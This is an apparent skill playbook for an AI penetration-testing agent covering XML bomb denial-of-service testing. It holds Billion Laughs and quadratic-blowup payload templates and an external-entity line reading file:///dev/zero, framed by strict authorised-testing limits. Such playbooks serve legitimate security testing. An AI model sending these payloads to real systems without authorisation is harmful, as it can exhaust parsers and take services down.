---
name: xml-bomb
description: >-
  XML entity-expansion DoS testing (Billion Laughs / quadratic blowup). Use when
  an endpoint parses XML with external/internal DTD or entity expansion enabled
  (SOAP, XML-RPC, SAML, XML upload). Distinct from XXE (which reads files) — this
  is resource exhaustion via nested entity expansion.
---

> **网页流执行适配（落实 sec-workflow §0.1 铁律 #2 · 强制）**：完整约束见 `sec-workflow/references/playbook_contract.md` §网页流适配（secbrowser 唯一底座、RPC 单一真相源 `secbrowser-agent/references/api.md`、禁止手拼重放）。

> **本类 secbrowser 验证思路**：XML 炸弹 =「嵌套实体指数级展开」打解析器资源。① 先确认入口解析 XML 且**未禁用 DTD/实体**（SOAP/XML-RPC/SAML/XML 上传）。② 测：Billion Laughs（9 层 `&lol9;` 展开 10^9）、Quadratic Blowup（单实体展开大文本）、外部实体 + 大文件。③ 判定：解析延迟陡增/内存暴涨/解析器拒绝服务——**只测抗性**。④ 红线（最严）：**只限授权自有/测试环境、极低速率、单个小 payload、不复用生产解析器**；**绝不附带外部实体打内网/读文件**（那是 XXE，属另类）；不实际打瘫。

**执行契约（照 sec-workflow 执行）**：完整执行契约见 `sec-workflow/references/playbook_contract.md` §执行契约（载荷原样使用、落库前对照 checklist·CWE·OWASP·评级、对齐 `sec-report` §1.1）。

### 速查
- 触发关键词：XML 解析端点、SOAP/XML-RPC/SAML、接受 DTD/实体、XML 上传
- 核心检测（Billion Laughs）：
```xml
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 ... 9 层 &lol9; 展开 10^9 次
]>
<lolz>&lol9;</lolz>
```
- 验证要点：
  - 嵌套实体展开是否受限（解析器应有实体展开深度/数量上限）
  - Quadratic Blowup（单实体展开大文本，O(n^2)）
  - 与 XXE 区分：本类只耗资源，不读文件/打内网

# SKILL: XML Bomb (Entity Expansion DoS) — Expert Attack Playbook

> **AI LOAD INSTRUCTION**: XML bomb = nested entity expansion exhausting parser memory/CPU (Billion Laughs CVE-2003-1564 class, quadratic blowup). Targets XML parsers with DTD/entity expansion enabled (SOAP, XML-RPC, SAML, XML upload). Distinct from XXE — this is DoS via expansion, NOT file read / SSRF.

## 1. CORE CONCEPT

实体可引用其它实体，嵌套引用导致**指数级**文本展开：
```
&lol9; 展开 10^9 次 "lol"  =>  GB 级内存，仅数百字节 payload
```
解析器若不限实体展开深度/数量，小 payload 即可耗尽资源。

## 2. DETECTION & PAYLOADS

### Billion Laughs (exponential)
```xml
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol3 "&lol2;&lol2;...&lol2;">   <!-- 9 levels -->
]>
<lolz>&lol9;</lolz>
```

### Quadratic Blowup (single entity, linear*linear)
```xml
<!DOCTYPE bomb [
 <!ENTITY a "aaaa... (50KB) ...">
]>
<bomb>&a;&a;&a;... (many &a;) ...</bomb>
```

### External + large (also tests XXE boundary)
```xml
<!ENTITY x SYSTEM "file:///dev/zero">   # this crosses into XXE — separate class
```

## 3. TESTING CHECKLIST
```
□ 入口 XML 解析且未禁用 DTD/实体
□ Billion Laughs 指数展开是否被限（深度/数量上限）
□ Quadratic Blowup 单实体大文本
□ 与 XXE 严格区分（本类不读文件/不打内网）
□ 只测解析器抗性，单 payload 低速
```

> 判定硬门槛：解析器在**单 payload 低速**下即出现延迟/内存异常偏离基线才记发现；满载打瘫不合规。红线（最严）：**仅授权自有/测试环境、极低速率、单 payload、不复用生产解析器**；**绝不附带外部实体读文件/打内网**（那是 XXE 另类）、不实际打瘫。
